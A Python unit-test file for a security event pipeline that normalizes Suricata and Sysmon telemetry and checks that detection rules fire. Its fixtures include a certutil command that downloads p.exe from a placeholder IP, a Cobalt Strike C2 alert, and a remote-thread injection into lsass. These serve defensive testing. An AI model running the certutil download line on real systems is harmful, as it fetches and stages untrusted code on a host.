import unittest
from datetime import datetime, timezone

from backend.app.security.detection_engine import evaluate_detection
from backend.app.security.normalizer import (
    NormalizationError,
    normalize_generic_source_payload,
    normalize_suricata_payload,
    normalize_sysmon_payload,
)
from backend.forwarders.suricata_forwarder import build_event_payload


class SuricataAndSysmonIntegrationTests(unittest.TestCase):
    def test_suricata_eve_alert_compact_tz_and_iface_fallback(self) -> None:
        raw = {
            "timestamp": "2026-12-18T20:14:23.123456+0000",
            "event_type": "alert",
            "flow_id": "1234567890",
            "in_iface": "eth0",
            "src_ip": "198.51.100.42",
            "src_port": 51234,
            "dest_ip": "10.0.1.15",
            "dest_port": 443,
            "proto": "TCP",
            "community_id": "1:abc123==",
            "alert": {
                "action": "allowed",
                "signature_id": 2029911,
                "signature": "ET TROJAN Cobalt Strike Beacon",
                "category": "trojan-activity",
                "severity": 1,
            },
            "tls": {"sni": "c2.example.invalid"},
        }
        telemetry = normalize_suricata_payload(raw)
        self.assertEqual(telemetry.event_id, "SURICATA-1234567890")
        self.assertEqual(telemetry.timestamp, datetime(2026, 12, 18, 20, 14, 23, 123456, tzinfo=timezone.utc))
        self.assertEqual(telemetry.host, "suricata-eth0")
        self.assertEqual(telemetry.source_tool, "Suricata")
        self.assertEqual(telemetry.severity, "critical")
        self.assertEqual(telemetry.source_ip, "198.51.100.42")
        self.assertEqual(telemetry.destination_ip, "10.0.1.15")
        self.assertIn("tls_sni=c2.example.invalid", telemetry.description)
        self.assertIn("sni:c2.example.invalid", telemetry.evidence_references)

        detection = evaluate_detection(telemetry)
        self.assertTrue(detection.should_generate_alert)
        matched_ids = {r["rule_id"] for r in detection.matched_rules}
        self.assertIn("RULE-TG-009", matched_ids)
        self.assertIn("RULE-TG-005", matched_ids)

    def test_suricata_dns_non_alert_event(self) -> None:
        raw = {
            "timestamp": "2026-12-18T20:15:00+0000",
            "event_type": "dns",
            "flow_id": "999000",
            "sensor": "fw-dmz-01",
            "src_ip": "10.0.0.8",
            "dest_ip": "8.8.8.8",
            "proto": "UDP",
            "dest_port": 53,
            "dns": {"rrname": "status.example.com"},
        }
        telemetry = normalize_suricata_payload(raw)
        self.assertEqual(telemetry.severity, "low")
        self.assertIn("dns_query=status.example.com", telemetry.description)
        self.assertIn("dns:status.example.com", telemetry.evidence_references)

    def test_suricata_rejects_missing_required_fields(self) -> None:
        with self.assertRaises(NormalizationError):
            normalize_suricata_payload({"timestamp": "2026-12-18T20:15:00Z"})
        with self.assertRaises(NormalizationError):
            normalize_suricata_payload({"timestamp": "2026-12-18T20:15:00Z", "flow_id": "1"})

    def test_sysmon_winlogbeat_envelope_and_lolbin_detection(self) -> None:
        payload = {
            "@timestamp": "2026-12-18T20:20:00.000Z",
            "winlog": {
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "event_id": 1,
                "record_id": 88442,
                "computer_name": "WS-FIN-01.corp.local",
                "event_data": {
                    "Image": "C:\\Windows\\System32\\certutil.exe",
                    "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                    "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.5/p.exe C:\\Temp\\p.exe",
                    "User": "CORP\\alice",
                    "Hashes": "SHA256=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                },
            },
        }
        telemetry = normalize_generic_source_payload(payload)
        self.assertEqual(telemetry.event_id, "SYSMON-88442")
        self.assertEqual(telemetry.source_tool, "Sysmon")
        self.assertEqual(telemetry.host, "WS-FIN-01.corp.local")
        self.assertEqual(telemetry.username, "CORP\\alice")
        self.assertIn("ParentImage=C:\\Windows\\System32\\cmd.exe", telemetry.description)
        self.assertIn("certutil.exe -urlcache", telemetry.description)

        detection = evaluate_detection(telemetry)
        self.assertTrue(detection.should_generate_alert)
        matched_ids = {r["rule_id"] for r in detection.matched_rules}
        self.assertIn("RULE-TG-010", matched_ids)

    def test_sysmon_wazuh_forwarded_envelope_eid8(self) -> None:
        payload = {
            "data": {
                "win": {
                    "system": {
                        "eventID": "8",
                        "eventRecordID": "55102",
                        "computer": "DC-01",
                        "systemTime": "2026-12-18T20:25:00.100Z",
                    },
                    "eventdata": {
                        "SourceImage": "C:\\Temp\\loader.exe",
                        "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                        "RuleName": "technique_id=T1055",
                    },
                }
            }
        }
        telemetry = normalize_sysmon_payload(payload)
        self.assertEqual(telemetry.event_id, "SYSMON-55102")
        self.assertEqual(telemetry.host, "DC-01")
        self.assertEqual(telemetry.severity, "high")
        self.assertEqual(telemetry.event_type, "Sysmon CreateRemoteThread")
        self.assertEqual(telemetry.rule_id, "technique_id=T1055")

        detection = evaluate_detection(telemetry)
        matched_ids = {r["rule_id"] for r in detection.matched_rules}
        self.assertIn("RULE-TG-006", matched_ids)
        self.assertIn("RULE-TG-010", matched_ids)

    def test_suricata_forwarder_filter_and_stable_event_id(self) -> None:
        ignored = build_event_payload(
            {"event_type": "stats", "timestamp": "2026-12-18T20:00:00+0000"},
            sensor_name="edge-01",
            allowed_types={"alert"},
        )
        self.assertIsNone(ignored)

        alert_raw = {
            "event_type": "alert",
            "flow_id": 4242,
            "timestamp": "2026-12-18T20:00:00+0000",
            "alert": {"signature_id": 2001219, "signature": "ET SCAN Nmap", "severity": 2},
        }
        enriched_a = build_event_payload(alert_raw, sensor_name="edge-01", allowed_types={"alert"})
        enriched_b = build_event_payload(alert_raw, sensor_name="edge-01", allowed_types={"alert"})
        self.assertIsNotNone(enriched_a)
        assert enriched_a is not None and enriched_b is not None
        self.assertEqual(enriched_a["sensor"], "edge-01")
        self.assertEqual(enriched_a["event_id"], enriched_b["event_id"])
        self.assertTrue(enriched_a["event_id"].startswith("4242-2001219-"))


if __name__ == "__main__":
    unittest.main()
